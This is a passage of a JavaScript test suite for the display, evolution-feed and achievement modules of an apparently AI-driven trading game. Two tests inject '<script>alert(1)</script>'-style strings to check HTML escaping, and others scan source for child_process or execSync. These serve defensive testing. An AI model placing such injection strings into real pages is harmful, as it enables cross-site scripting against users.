      sen:  { vote: "LONG",  conviction: 0.8,  reasoning: "crowd bullish" },
      risk: { vote: "HOLD",  conviction: 0.75, reasoning: "Risk parameters within limits" },
    },
  };

  // ── 1. Vote breakdown renders exactly the fixture decision ───────────

  it("renders all 5 agents with exactly the votes and convictions in the decision object", () => {
    const b = P9.normalizeVoteBreakdown(FIXTURE_DECISION);
    expect(b.rows.length).toBe(5);
    expect(b.rows.map((r) => r.key)).toEqual(["mom", "vol", "pol", "sen", "risk"]);
    expect(b.rows.map((r) => r.vote)).toEqual(["LONG", "LONG", "SHORT", "LONG", "HOLD"]);
    expect(b.rows.map((r) => r.conviction)).toEqual([0.72, 0.7, 0.61, 0.8, 0.75]);
    expect(b.rows.every((r) => r.hasVote)).toBe(true);
    expect(b.consensus).toEqual({ direction: "LONG", agree: 3, voters: 4 });
    expect(b.token).toBe("BTC");

    const html = P9.renderVoteBreakdownHTML(FIXTURE_DECISION);
    expect(html).toContain("MOM · LONG 72%");
    expect(html).toContain("VOL · LONG 70%");
    expect(html).toContain("POL · SHORT 61%");
    expect(html).toContain("SEN · LONG 80%");
    expect(html).toContain("RISK · HOLD 75%");
    expect(html).toContain("Consensus LONG — 3/4 voting agents agree · BTC");
  });

  it("renders a decision with a missing agent as 'no vote', never a guessed vote", () => {
    const missing = {
      token: "ETH",
      method: "HOLD",
      ensemble: {
        mom: { vote: "HOLD", conviction: 0.55, reasoning: "weak signal" },
        vol: { vote: "HOLD", conviction: 0.55, reasoning: "Choppy" },
        // pol absent entirely; sen has an unknown vote; risk absent
        sen: { vote: "MOON", conviction: 0.9, reasoning: "not a direction" },
      },
    };
    const b = P9.normalizeVoteBreakdown(missing);
    const byKey = {};
    b.rows.forEach((r) => { byKey[r.key] = r; });
    expect(byKey.pol.vote).toBe("NO VOTE");
    expect(byKey.pol.hasVote).toBe(false);
    expect(byKey.pol.conviction).toBe(null);
    expect(byKey.risk.vote).toBe("NO VOTE");
    expect(byKey.risk.hasVote).toBe(false);
    expect(byKey.sen.vote).toBe("NO VOTE"); // unknown direction is not a vote
    expect(byKey.sen.hasVote).toBe(false);
    expect(byKey.mom.vote).toBe("HOLD");
    expect(b.consensus).toEqual({ direction: "HOLD", agree: 2, voters: 4 });

    const html = P9.renderVoteBreakdownHTML(missing);
    expect(html).toContain("POL · no vote");
    expect(html).toContain("RISK · no vote");
    expect(html).toContain("SEN · no vote");
    expect(html.includes("MOON")).toBe(false);
    // A null / empty decision renders five "no vote" chips, not a crash.
    const empty = P9.renderVoteBreakdownHTML(null);
    expect((empty.match(/no vote/g) || []).length).toBe(5);
    expect(empty.includes("Consensus")).toBe(false);
  });

  it("shows no conviction percentage when the decision carries none", () => {
    const noConv = {
      method: "SPOT SHORT",
      ensemble: {
        mom: { vote: "SHORT" }, // conviction missing
        vol: { vote: "SHORT", conviction: NaN },
        pol: { vote: "HOLD", conviction: "high" },
        sen: { vote: "SHORT", conviction: 0.66 },
        risk: { vote: "HOLD", conviction: 0.75 },
      },
    };
    const b = P9.normalizeVoteBreakdown(noConv);
    expect(b.rows[0].conviction).toBe(null);
    expect(b.rows[1].conviction).toBe(null);
    expect(b.rows[2].conviction).toBe(null);
    expect(b.rows[3].conviction).toBe(0.66);
    const html = P9.renderVoteBreakdownHTML(noConv);
    expect(html).toContain("MOM · SHORT</span>");
    expect(html).toContain("SEN · SHORT 66%");
    expect(html).toContain("Consensus SHORT — 3/4 voting agents agree");
  });

  it("escapes reasoning text instead of injecting it into the page", () => {
    const evil = {
      method: "HOLD",
      ensemble: {
        mom: { vote: "HOLD", conviction: 0.5, reasoning: '"><script>alert(1)</script>' },
        vol: { vote: "HOLD", conviction: 0.5, reasoning: "" },
        pol: { vote: "HOLD", conviction: 0.5, reasoning: "" },
        sen: { vote: "HOLD", conviction: 0.5, reasoning: "" },
        risk: { vote: "HOLD", conviction: 0.5, reasoning: "" },
      },
    };
    const html = P9.renderVoteBreakdownHTML(evil);
    expect(html.includes("<script>")).toBe(false);
    expect(html.includes("&lt;script&gt;")).toBe(true);
  });

  it("risk is marked veto-only and never counts in the consensus tally", () => {
    // Risk alone voting LONG must not make the consensus 4/4.
    const d = {
      method: "HOLD",
      ensemble: {
        mom: { vote: "HOLD", conviction: 0.5, reasoning: "" },
        vol: { vote: "HOLD", conviction: 0.5, reasoning: "" },
        pol: { vote: "HOLD", conviction: 0.5, reasoning: "" },
        sen: { vote: "HOLD", conviction: 0.5, reasoning: "" },
        risk: { vote: "LONG", conviction: 0.9, reasoning: "approving" },
      },
    };
    const b = P9.normalizeVoteBreakdown(d);
    expect(b.rows[4].vetoOnly).toBe(true);
    expect(b.consensus).toEqual({ direction: "HOLD", agree: 4, voters: 4 });
    expect(P9.renderVoteBreakdownHTML(d)).toContain("veto only, not in the tally");
  });

  // ── 2. Groq forecast record — labelled first read, nothing else ───────

  it("labels the Groq forecast record as a first read (n=7) and shows nothing for unmeasured providers", () => {
    const rec = P9.getForecastRecord("groq");
    expect(rec.model).toBe("openai/gpt-oss-120b");
    expect(rec.nDirectional).toBe(7);
    expect(rec.hits).toBe(5);
    expect(rec.hitRate).toBeCloseTo(5 / 7, 6);
    expect(rec.brier).toBeCloseTo(0.238, 3);
    expect(P9.getForecastRecord("openai")).toBe(null);
    expect(P9.getForecastRecord("anthropic")).toBe(null);
    expect(P9.getForecastRecord("xai")).toBe(null);
    expect(P9.getForecastRecord("nope")).toBe(null);

    const html = P9.renderVoteBreakdownHTML(FIXTURE_DECISION);
    expect(html).toContain("Groq forecast record (first read, n=7)");
    expect(html).toContain("5/7 directional hits (71.4%)");
    expect(html).toContain("Brier 0.238");
    expect(html).toContain("BTC 4h");
    expect(html).toContain("not a verdict on agent skill");
    expect(html.includes("OpenAI forecast record")).toBe(false);
    expect(html.includes("Anthropic forecast record")).toBe(false);
    expect(html.includes("xAI forecast record")).toBe(false);
    // The record numbers match the Phase 5 measurement file exactly.
    const measured = JSON.parse(fs.readFileSync(
      "/home/hatch/workspace/quant-lab/ai-forecast-measurements/groq-btc-4h-2026-12-05.json", "utf8"));
    expect(rec.hitRate).toBe(measured.score.hitRate);
    expect(rec.brier).toBeCloseTo(measured.score.brier, 5);
    expect(rec.nDirectional).toBe(measured.score.nDirectional);
    expect(rec.hits).toBe(measured.score.hits);
  });

  // ── 3. Scan state machine ──────────────────────────────────────────────

  it("scanning is active only between decision-start and decision-land; the reveal payload equals the decision payload", () => {
    const st = P9.createDecisionScanState();
    expect(st.state).toBe("idle");
    expect(st.isScanning()).toBe(false);
    expect(st.land(FIXTURE_DECISION)).toBe(null); // no scan in flight: no-op

    expect(st.start()).toBe(true);
    expect(st.state).toBe("scanning");
    expect(st.isScanning()).toBe(true);
    expect(st.start()).toBe(false); // second start is a no-op, stays scanning

    const landed = st.land(FIXTURE_DECISION);
    expect(landed).toBe(FIXTURE_DECISION); // same reference, no transformation
    expect(st.isScanning()).toBe(false);
    expect(st.state).toBe("landed");
    expect(st.land(FIXTURE_DECISION)).toBe(null); // already landed: no-op

    st.reset();
    expect(st.state).toBe("idle");
    expect(st.start()).toBe(true); // reusable for the next spin
    expect(st.land(FIXTURE_DECISION)).toBe(FIXTURE_DECISION);
  });

  it("the consensus direction mapping matches the reel-3 verdict mapping", () => {
    expect(P9.consensusDirection({ method: "SPOT LONG" })).toBe("LONG");
    expect(P9.consensusDirection({ method: "PERP SHORT" })).toBe("SHORT");
    expect(P9.consensusDirection({ method: "HOLD" })).toBe("HOLD");
    expect(P9.consensusDirection({})).toBe(null);
    expect(P9.consensusDirection(null)).toBe(null);
  });

  // ── 4. No randomness, no wallet, no trading action in this module ──────

  it("the module has no random source, no wallet access and no trade path", () => {
    const src = fs.readFileSync("./services/Phase9VoteDisplay.js", "utf8");
    expect(src.includes("Math.random")).toBe(false);
    expect(src.includes("child_process")).toBe(false);
    expect(src.includes("execSync")).toBe(false);
    expect(src.includes("fetch(")).toBe(false);
    // The module has no requires at all: no I/O, no process access, no
    // network, no trade path — it only formats the object it is handed.
    expect(src.includes("require(")).toBe(false);
    expect(src.includes("process.env")).toBe(false);
  });

  // ── 5. index.html wiring ───────────────────────────────────────────────

  it("index.html wires the scan around the real decision and the battle reveal around the real votes", () => {
    const html = fs.readFileSync("./index.html", "utf8");

    // Module loaded before the app scripts that use it.
    expect(html).toContain('<script src="services/Phase9VoteDisplay.js" defer></script>');

    // Breakdown element exists in the bot card markup and is NOT hidden
    // in fleet view (the fleet hide list must not name it).
    expect(html).toContain('id="vbreak-${bot.id}"');
    const fleetStart = html.indexOf(".fleet-view .m-strats,");
    const fleetBlock = html.slice(fleetStart, fleetStart + 400);
    expect(fleetBlock.includes("vote-breakdown")).toBe(false);

    // spinBot: scan starts just before callAI, lands on the returned
    // decision, and is stopped if callAI throws. No other start/stop.
    const spinStart = html.indexOf("async function spinBot(id){");
    expect(spinStart > 0).toBe(true);
    const spinBody = html.slice(spinStart, spinStart + 4500);
    expect(spinBody).toContain("startDecisionScan(id);");
    expect(spinBody).toContain("decision=await callAI(market,bot.bet,id,bot);");
    expect(spinBody).toContain("landDecisionScan(id, decision);");
    expect(spinBody).toContain("catch(e){ stopDecisionScan(id); throw e; }");
    expect(spinBody.indexOf("startDecisionScan(id);"))
      .toBeLessThan(spinBody.indexOf("decision=await callAI("));
    expect(spinBody.indexOf("decision=await callAI("))
      .toBeLessThan(spinBody.indexOf("landDecisionScan(id, decision);"));

    // callAI reveals votes in order from the real allResults object.
    expect(html).toContain("revealVotesInOrder(botId, allResults);");
    expect(html).toContain("function revealVotesInOrder(botId, ensemble){");
    // The reveal still calls updateAgentCard per agent (vote text lands
    // immediately); only the pulse highlight is staggered.
    const revealStart = html.indexOf("function revealVotesInOrder(botId, ensemble){");
    const revealBody = html.slice(revealStart, revealStart + 900);
    expect(revealBody).toContain("updateAgentCard(botId,key,result);");
    expect(revealBody).toContain("i*90");
    expect(revealBody).toContain("p9-battle");

    // Glue renders from the decision object handed to it, never from a
    // re-derived or random source.
    expect(html).toContain("el.innerHTML=P9.renderVoteBreakdownHTML(decision);");
    expect(html).toContain("function renderVoteBreakdown(botId, decision){");
    expect(html).toContain("function landDecisionScan(botId, decision){");
    expect(html).toContain("const landed=st.land(decision);");
  });

  it("the battle/scan CSS is transform-only and reel 3 still lands on the real decision", () => {
    const html = fs.readFileSync("./index.html", "utf8");
    expect(html).toContain("@keyframes p9battle");
    expect(html).toContain("@keyframes p9scan");
    const battleStart = html.indexOf("@keyframes p9battle");
    const battleBody = html.slice(battleStart, battleStart + 200);
    expect(battleBody).toContain("scale(");
    const scanStart = html.indexOf("@keyframes p9scan");
    const scanBody = html.slice(scanStart, scanStart + 200);
    expect(scanBody).toContain("translateX(");
    // Shimmer sits above the thinking overlay, below the result overlay,
    // and can never intercept clicks.
    expect(html).toContain(".machine.p9-scanning::after");
    expect(html).toContain("pointer-events:none");
    // Reel 3 verdict mapping untouched: LONG/SHORT/HOLD from the decision.
    expect(html).toContain("const vi=decision.method==='HOLD'?2:(decision.method.includes('SHORT')?1:0);");
    expect(html).toContain("spinReel(`mt2-${id}`,vi+VERDICT_SYMBOLS.length,VERDICT_SYMBOLS.length*3,120,IH)");
  });
});

// Phase 9 Worker C — Evolution events feed / signal discovery / game achievements
// (SNIPPET — merge into tests.js).
//
// Tests the pure module services/Phase9GameLayer.js plus the LabResultsStore
// gate totals (registry + quant-lab sources) and the index.html wiring
// (learn-panel sections, feed/discovery/achievement glue, counter hooks).
// No test touches the real wallet or the mm CLI. No random source is used
// anywhere in this work. No test touches the paper trade ledger: the only
// storage key the achievements module ever writes is
// tradeArena.gameAchievements.v1 (asserted below with a fake storage).
//
// NOTE on the harness: tests.js `expect` has no `.not` — negations are
// written as `expect(x.includes(y)).toBe(false)` / `expect(re.test(x)).toBe(false)`.

describe("Phase 9 Worker C — Evolution events feed", () => {
  const P9G = require("./services/Phase9GameLayer.js");
  const EVO = require("./services/EvolutionService.js");
  const LAB = require("./services/LabResultsStore.js");

  // Hand-built fixture in the exact EvolutionService event shape (see
  // services/EvolutionService.js processGeneration): generation, timestamp,
  // leader/second/bottom, separation, selection, pips[], retirements[],
  // labGate, coalesced, notes. Only these types may appear in the feed.
  const FIXTURE_EVENTS = [
    {
      generation: 3,
      timestamp: "2026-12-06T06:00:00.000Z",
      leader: "mom",
      second: "vol",
      bottom: "pol",
      separation: { leader: "mom", second: "vol", bottom: "pol", gap: 60, noiseBand: 50.6, label: "weak", windowMatchesPerAgent: 10 },
      selection: {
        replacedAgent: "sen", oldVersionId: "sen@v2", newVersionId: "sen@v3",
        parentVersionId: "mom@v2", parentAgent: "mom",
        mutation: [{ gene: "weight", from: 1, to: 0.96 }],
        significance: "weak"
      },
      pips: [
        { agent: "pol", action: "opened", generation: 3, windowWr: 0.2, windowMatches: 10,
          trigger: { windowWr: 0.2, windowMatches: 10, threshold: 0.4, minMatches: 5 },
          changes: [{ gene: "weight", from: 1, to: 0.4 }, { gene: "learnRate", from: 0.15, to: 0.2 }] },
        { agent: "vol", action: "still-failing", generation: 3, windowWr: 0.3, windowMatches: 10, consecutiveFailures: 1 }
      ],
      retirements: [],
      labGate: { gatedTests: 118, passes: 0 },
      coalesced: false,
      notes: []
    },
    {
      generation: 4,
      timestamp: "2026-12-06T06:30:00.000Z",
      leader: "vol",
      second: "mom",
      bottom: "sen",
      separation: { leader: "vol", second: "mom", bottom: "sen", gap: 20, noiseBand: 50.6, label: "noise", windowMatchesPerAgent: 10 },
      selection: null,
      pips: [
        { agent: "pol", action: "recovered", generation: 4, windowWr: 0.5, windowMatches: 10 },
        { agent: "sen", action: "holding", generation: 4, windowWr: 0.42, windowMatches: 10, consecutiveFailures: 0 },
        // A pip entry with action 'retired' duplicates the retirements[]
        // entry below — the feed must render the retirement once, from
        // retirements[], and never as a second PIP row.
        { agent: "mom", action: "retired", generation: 4, windowWr: 0.1, windowMatches: 10, consecutiveFailures: 2 }
      ],
      retirements: [
        { agent: "mom", versionId: "mom@v2",
          reason: "PIP failed 2 consecutive generation reviews (windowed WR 10.0% < 40%)",
          replacementId: "mom@v3", parentVersionId: "vol@v1" }
      ],
      labGate: { gatedTests: 118, passes: 0 },
      coalesced: false,
      notes: ["No selection this generation: every voter is on a PIP or was just retired by one."]
    }
  ];

  // Real events from the real service (seeded, deterministic): baseline at
  // generation 0, then a generation-1 crossing where POL fails its window
  // (WR 0.2 < 0.40, opens a PIP) and SEN is selected on a noise separation.
  function realServiceEvents() {
    const store = new LAB.LabResultsStore({ rootDir: __dirname });
    const svc = new EVO.EvolutionService({ seed: 5, labStore: store });
    const elo = (gen, ratings, matches, wins) => {
      const agents = {};
      ["mom", "vol", "pol", "sen", "risk"].forEach((k) => {
        agents[k] = { rating: ratings[k], matches: matches[k], wins: wins[k], losses: matches[k] - wins[k] };
      });
      return { generation: gen, agents };
    };
    const m25 = { mom: 25, vol: 25, pol: 25, sen: 25, risk: 25 };
    const w25 = { mom: 12, vol: 13, pol: 11, sen: 12, risk: 12 };
    const s = svc.processEloSync(
      elo(0, { mom: 1200, vol: 1200, pol: 1200, sen: 1200, risk: 1200 }, m25, w25),
      null, "0xphase9c").state;
    const r = svc.processEloSync(
      elo(1, { mom: 1250, vol: 1210, pol: 1150, sen: 1200, risk: 1200 },
        { mom: 35, vol: 35, pol: 35, sen: 35, risk: 35 },
        { mom: 18, vol: 17, pol: 13, sen: 17, risk: 17 }),
      s, "0xphase9c");
    return r.events;
  }

  it("renders exactly the events in a fixture summary — selection, PIPs, retirement, ancestry", () => {
    const html = P9G.evolutionFeedHTML(FIXTURE_EVENTS);
    // 2 events: gen 3 = header + selection + 2 pips (4 rows);
    // gen 4 = header + 2 pips + 1 retirement + 1 note (5 rows).
    expect((html.match(/p9c-feed-row/g) || []).length).toBe(9);
    // Selection with ancestry (parent version id).
    expect(html).toContain("SELECTION — SEN sen@v2 → sen@v3 (parent mom@v2) · weak");
    expect(html).toContain("mutation: weight 1 → 0.96");
    // PIP actions, each with its real trigger data.
    expect(html).toContain("PIP OPENED — POL: window win rate 20.0% &lt; 40% (10 matches) · weight 1 → 0.4 · learnRate 0.15 → 0.2");
    expect(html).toContain("PIP STILL FAILING — VOL: window win rate 30.0% &lt; 40% · 1 consecutive failed review(s)");
    expect(html).toContain("PIP RECOVERED — POL: window win rate 50.0% ≥ 45% — pre-PIP genome restored");
    expect(html).toContain("PIP HOLDING — SEN: window win rate 42.0% — between trigger and recovery, no change");
    // Retirement rendered once, from retirements[], with parent (ancestry).
    expect(html).toContain("RETIREMENT — MOM mom@v2 retired: PIP failed 2 consecutive generation reviews (windowed WR 10.0% &lt; 40%) → mom@v3 (parent vol@v1)");
    expect((html.match(/mom@v2 retired/g) || []).length).toBe(1);
    expect(html.includes("PIP RETIRED")).toBe(false);
    // Generation headers carry leader + separation label; newest first.
    expect(html.indexOf("Gen 4")).toBeLessThan(html.indexOf("Gen 3"));
    expect(html).toContain("leader VOL · separation noise (gap 20 vs 50.6-pt noise band)");
    expect(html).toContain("No selection this generation: every voter is on a PIP or was just retired by one.");
    // Footer: count + source + lab gate stamped on the latest event.
    expect(html).toContain("Showing 2 of 2 recorded events");
    expect(html).toContain("source: EvolutionService · /api/evolution");
    expect(html).toContain("lab gate at latest event: 118 tested, 0 passed");
  });

  it("renders real EvolutionService output — selection, PIP, noise label, gate stamp", () => {
    const events = realServiceEvents();
    expect(events.length).toBe(1);
    const html = P9G.evolutionFeedHTML(events);
    expect((html.match(/p9c-feed-row/g) || []).length).toBe(4); // header + selection + pip + note
    expect(html).toContain("SELECTION — SEN sen@v1 → sen@v2 (parent mom@v1) · noise");
    expect(html).toContain("PIP OPENED — POL: window win rate 20.0% &lt; 40% (10 matches)");
    expect(html).toContain("Selection on noise: leader lead of 40 is inside the 50.6-point random-walk band.");
    expect(html).toContain("lab gate at latest event: 118 tested, 0 passed");
  });

  it("empty summary renders the honest empty state, never a fabricated event", () => {
    [ [], null, undefined ].forEach((input) => {
      const html = P9G.evolutionFeedHTML(input);
      expect(html).toContain("No evolution events yet");
      expect(html).toContain('data-state="empty"');
      expect(html.includes("p9c-feed-row")).toBe(false);
      expect(html.includes("SELECTION")).toBe(false);
      expect(html.includes("sen@v")).toBe(false);
      expect(html.includes("PIP OPENED")).toBe(false);
    });
  });

  it("an unavailable fetch is distinct from the empty state — nothing is shown either way", () => {
    const html = P9G.evolutionFeedHTML(null, { unavailable: true });
    expect(html).toContain("Evolution events unavailable");
    expect(html).toContain('data-state="unavailable"');
    expect(html.includes("No evolution events yet")).toBe(false);
    expect(html.includes("p9c-feed-row")).toBe(false);
  });

  it("unknown fields on an event are ignored, and event text is escaped", () => {
    const ev = JSON.parse(JSON.stringify(FIXTURE_EVENTS[0]));
    ev.bogusField = "BOGUS_MARKER_NEVER_RENDER";
    ev.retirements = [{
      agent: "sen", versionId: "sen@v9",
      reason: "<script>alert(1)</script>",
      replacementId: "sen@v10", parentVersionId: "mom@v1"
    }];
    const html = P9G.evolutionFeedHTML([ev]);
    expect(html.includes("BOGUS_MARKER_NEVER_RENDER")).toBe(false);
    expect(html.includes("<script>alert(1)</script>")).toBe(false);
    expect(html).toContain("&lt;script&gt;alert(1)&lt;/script&gt;");
  });

  it("caps the feed at maxEntries, newest first", () => {
    const many = [];
    for (let g = 1; g <= 25; g++) {
      many.push({
        generation: g, timestamp: "2026-12-06T06:00:00.000Z", leader: "mom",
        separation: { label: "noise", gap: 1, noiseBand: 50.6 },
        selection: null, pips: [], retirements: [], notes: []
      });
    }
    const html = P9G.evolutionFeedHTML(many);
    expect((html.match(/data-kind="generation"/g) || []).length).toBe(20);
    expect(html).toContain("Showing 20 of 25 recorded events");
    expect(html).toContain("Gen 25");
    expect(html.includes("Gen 5 ·")).toBe(false);
  });
});

describe("Phase 9 Worker C — Signal discovery display", () => {
  const P9G = require("./services/Phase9GameLayer.js");

  it("with 0 gate passes it shows only the honest empty state — 118 tested, 0 passed", () => {
    const html = P9G.signalDiscoveryHTML({ gatedTests: 118, passes: 0, passedFamilies: [] });
    expect(html).toContain("No validated signals yet — 118 tested, 0 passed.");
    expect(html).toContain('data-state="empty"');
    expect(html).toContain("Exploratory screen hits are candidates for a future preregistered gate test");
    expect(html.includes("Passed the lab gate")).toBe(false);
    expect(html.includes("rare")).toBe(false);
    expect(html.includes("🎉")).toBe(false);
    expect(html.includes("leaderboard")).toBe(false);
    expect(html.includes("p9c-disc-pass")).toBe(false);
  });

  it("a fixture with a hypothetical passed signal renders it by name — wiring is real, not hardcoded empty", () => {
    const html = P9G.signalDiscoveryHTML({
      gatedTests: 119, passes: 1,
      passedFamilies: ["Volatility Singularity (weekly)"]
    });
    expect(html).toContain("Volatility Singularity (weekly)");
    expect(html).toContain("Passed the lab gate");
    expect(html).toContain('data-state="passed"');
    expect(html).toContain("1 validated signal — 119 tested.");
    expect(html.includes("No validated signals yet")).toBe(false);
  });

  it("passes with no returned family name invents no name", () => {
    const html = P9G.signalDiscoveryHTML({ gatedTests: 119, passes: 1, passedFamilies: [] });
    expect(html).toContain("no passed family name was returned");
    expect(html).toContain('data-state="passed-unnamed"');
    expect(html.includes("p9c-disc-pass")).toBe(false);
  });

  it("a missing gate state is unavailable, never a signal", () => {
    const html = P9G.signalDiscoveryHTML(null);
    expect(html).toContain("Signal discovery unavailable");
    expect(html).toContain('data-state="unavailable"');
    expect(html.includes("tested")).toBe(false);
    expect(html.includes("Passed the lab gate")).toBe(false);
  });

  it("live /api/lab-results totals feed the display: 0 passes, empty state with the live count", async () => {
    const app = require("./server.js");
    const server = app.listen(0);
    const base = `http://127.0.0.1:${server.address().port}`;
    try {
      const res = await fetch(`${base}/api/lab-results`);
      const data = await res.json();
      expect(res.status).toBe(200);
      expect(data.success).toBe(true);
      expect(data.totals.passes).toBe(0);
      // 115 registry failures + R116–R118 quant-lab tests = 118.
      expect(data.totals.gatedTests).toBe(118);
      expect(data.passedFamilies).toEqual([]);
      const html = P9G.signalDiscoveryHTML({
        gatedTests: data.totals.gatedTests,
        passes: data.totals.passes,
        passedFamilies: data.passedFamilies
      });
      expect(html).toContain("No validated signals yet — 118 tested, 0 passed.");
    } finally {
      await new Promise((resolve) => server.close(resolve));
    }
  });
});

describe("Phase 9 Worker C — Game achievements", () => {
  const P9G = require("./services/Phase9GameLayer.js");
  const fs = require("fs");

  function fakeStorage() {
    const store = {};
    return {
      store,
      getItem(k) { return Object.prototype.hasOwnProperty.call(store, k) ? store[k] : null; },
      setItem(k, v) { store[k] = String(v); }
    };
  }

  it("defines exactly three achievements, each with its trigger in plain text, none implying skill or profit", () => {
    expect(P9G.GAME_ACHIEVEMENT_DEFS.length).toBe(3);
    expect(P9G.GAME_ACHIEVEMENT_DEFS.map((d) => d.id)).toEqual(
      ["first-ssie-view", "ten-decisions", "first-evolution-event"]);
    P9G.GAME_ACHIEVEMENT_DEFS.forEach((d) => {
      expect(typeof d.title).toBe("string");
      expect(d.title.length).toBeGreaterThan(0);
      expect(typeof d.trigger).toBe("string");
      expect(d.trigger.length).toBeGreaterThan(0);
      expect(typeof d.threshold).toBe("number");
      expect(d.threshold).toBeGreaterThan(0);
      // No achievement may imply trading skill, profit, or predictive ability.
      expect(/profit|p&l|pnl|balance|win rate|streak|skill|predict|edge|rich|winner/i.test(d.title + " " + d.trigger)).toBe(false);
    });
  });

  it("each achievement unlocks only when its stated trigger condition is met", () => {
    const zero = { ssieViews: 0, decisionsObserved: 0, evolutionEventsSeen: 0 };
    expect(P9G.checkGameAchievements(zero, {})).toEqual([]);
    expect(P9G.checkGameAchievements({ ssieViews: 1, decisionsObserved: 0, evolutionEventsSeen: 0 }, {}))
      .toEqual(["first-ssie-view"]);
    expect(P9G.checkGameAchievements({ ssieViews: 0, decisionsObserved: 9, evolutionEventsSeen: 0 }, {}))
      .toEqual([]);
    expect(P9G.checkGameAchievements({ ssieViews: 0, decisionsObserved: 10, evolutionEventsSeen: 0 }, {}))
      .toEqual(["ten-decisions"]);
    expect(P9G.checkGameAchievements({ ssieViews: 0, decisionsObserved: 0, evolutionEventsSeen: 1 }, {}))
      .toEqual(["first-evolution-event"]);
    // Already unlocked is never re-reported.
    expect(P9G.checkGameAchievements(
      { ssieViews: 5, decisionsObserved: 50, evolutionEventsSeen: 3 },
      { "first-ssie-view": "2026-12-06T00:00:00.000Z", "ten-decisions": "2026-12-06T00:00:00.000Z", "first-evolution-event": "2026-12-06T00:00:00.000Z" }
    )).toEqual([]);
  });

  it("recordGameEvent increments only the named counter, unlocks on threshold, never mutates its input", () => {
    const before = P9G.createGameState();
    const r1 = P9G.recordGameEvent(before, "ssie-viewed");
    expect(before.counters.ssieViews).toBe(0); // input untouched
    expect(r1.state.counters.ssieViews).toBe(1);
    expect(r1.newlyUnlocked).toEqual(["first-ssie-view"]);
    expect(typeof r1.state.unlocked["first-ssie-view"]).toBe("string");

    let s = P9G.createGameState();
    for (let i = 0; i < 9; i++) s = P9G.recordGameEvent(s, "decision-observed").state;
    expect(s.counters.decisionsObserved).toBe(9);
    expect(s.unlocked["ten-decisions"]).toBe(undefined);
    const r10 = P9G.recordGameEvent(s, "decision-observed");
    expect(r10.state.counters.decisionsObserved).toBe(10);
    expect(r10.newlyUnlocked).toEqual(["ten-decisions"]);

    // Evolution counter keeps the max events seen, never rewinds.
    const e1 = P9G.recordGameEvent(P9G.createGameState(), "evolution-event-seen", 5);
    expect(e1.state.counters.evolutionEventsSeen).toBe(5);
    expect(e1.newlyUnlocked).toEqual(["first-evolution-event"]);
    const e2 = P9G.recordGameEvent(e1.state, "evolution-event-seen", 3);
    expect(e2.state.counters.evolutionEventsSeen).toBe(5);
    expect(e2.newlyUnlocked).toEqual([]);

    // Unknown kinds change nothing.
    const bad = P9G.recordGameEvent(P9G.createGameState(), "made-a-profit");
    expect(bad.state.counters).toEqual({ ssieViews: 0, decisionsObserved: 0, evolutionEventsSeen: 0 });
    expect(bad.newlyUnlocked).toEqual([]);
  });

  it("achievement state never writes to the trade ledger — exactly one storage key, no balance/P&L fields", () => {
    const storage = fakeStorage();
    const state = P9G.recordGameEvent(P9G.createGameState(), "ssie-viewed").state;
    P9G.saveGameState(storage, state);
    expect(Object.keys(storage.store)).toEqual([P9G.GAME_STORAGE_KEY]);
    expect(P9G.GAME_STORAGE_KEY).toBe("tradeArena.gameAchievements.v1");
    const saved = JSON.parse(storage.store[P9G.GAME_STORAGE_KEY]);
    expect(Object.keys(saved).sort()).toEqual(["counters", "unlocked"]);
    expect(Object.keys(saved.counters).sort()).toEqual(["decisionsObserved", "evolutionEventsSeen", "ssieViews"]);
    expect(/balance|pnl|p&l|trade|ledger|wallet|profit/i.test(JSON.stringify(saved))).toBe(false);
    // Round-trip through the same key.
    const loaded = P9G.loadGameState(storage);
    expect(loaded.counters.ssieViews).toBe(1);
    expect(typeof loaded.unlocked["first-ssie-view"]).toBe("string");
    // A corrupt stored value is discarded, not trusted.
    storage.setItem(P9G.GAME_STORAGE_KEY, "{not json");
    expect(P9G.loadGameState(storage)).toEqual(P9G.createGameState());
    // No storage at all (Node): in-memory fallback still round-trips.
    const mem = P9G.saveGameState(null, state);
    expect(P9G.loadGameState(null).counters.ssieViews).toBe(1);
    expect(mem.counters.ssieViews).toBe(1);
  });

  it("the module never fetches, never touches localStorage directly, and holds no ledger reference", () => {
    const src = fs.readFileSync("./services/Phase9GameLayer.js", "utf8");
    expect(src.includes("fetch(")).toBe(false);
    expect(src.includes("XMLHttpRequest")).toBe(false);
    // Storage is injected by the caller; the module never touches the
    // browser's localStorage directly (a comment may name the type).
    expect(src.includes("localStorage.getItem")).toBe(false);
    expect(src.includes("localStorage.setItem")).toBe(false);
    expect(src.includes("window.localStorage")).toBe(false);
    expect(src.includes("trade_arena")).toBe(false);
    expect(src.includes("users.json")).toBe(false);
    expect(src.includes("Math.random")).toBe(false);
  });

  it("achievementsHTML lists every achievement with its trigger and the game-only disclaimer", () => {
    const locked = P9G.achievementsHTML({});
    expect(locked).toContain("Game achievements only");
    expect(locked).toContain("No P&amp;L, no balance, no money, no skill implied.");
    P9G.GAME_ACHIEVEMENT_DEFS.forEach((d) => {
      expect(locked).toContain(d.title);
      expect(locked).toContain(d.trigger);
      expect(locked).toContain('data-state="locked" data-id="' + d.id + '"');
    });
    const unlocked = P9G.achievementsHTML({ "first-ssie-view": "2026-12-06T07:00:00.000Z" });
    expect(unlocked).toContain('data-state="unlocked" data-id="first-ssie-view"');
    expect(unlocked).toContain("unlocked 2026-12-06T07:00:00.000Z");
    expect(unlocked).toContain('data-state="locked" data-id="ten-decisions"');
  });
});

describe("Phase 9 Worker C — Lab gate totals (registry + quant-lab)", () => {
  const LAB = require("./services/LabResultsStore.js");
  const fs = require("fs");
  const os = require("os");
  const path = require("path");

  it("fixture: registry floor (115) + quant-lab cumulative (118) = totals 118, 0 passes", () => {
    const base = fs.mkdtempSync(path.join(os.tmpdir(), "p9c-lab-"));
    try {
      const repo = path.join(base, "repo");
      const ql = path.join(base, "quant-lab");
      fs.mkdirSync(path.join(repo, "strategies"), { recursive: true });
      fs.mkdirSync(ql, { recursive: true });
      fs.writeFileSync(
        path.join(repo, "strategies", "failed-strategies.json"),
        JSON.stringify({ totals: { labFailures: 115, labPasses: 0 } })
      );
      fs.writeFileSync(
        path.join(ql, "RESULTS_R118.md"),
        "# Results — Test #118\n\n- Cumulative count: **118 tests, 0 passes.**\n"
      );
      fs.writeFileSync(
        path.join(ql, "RESULTS_R117.md"),
        "# Results — Test #117\n\n- Cumulative count: **117 tests, 0 passes.**\n"
      );
      const s = new LAB.LabResultsStore({ rootDir: repo }).getSummary();
      expect(s.totals).toEqual({ gatedTests: 118, passes: 0 });
      expect(s.registry).toEqual({ gatedTests: 115, passes: 0 });
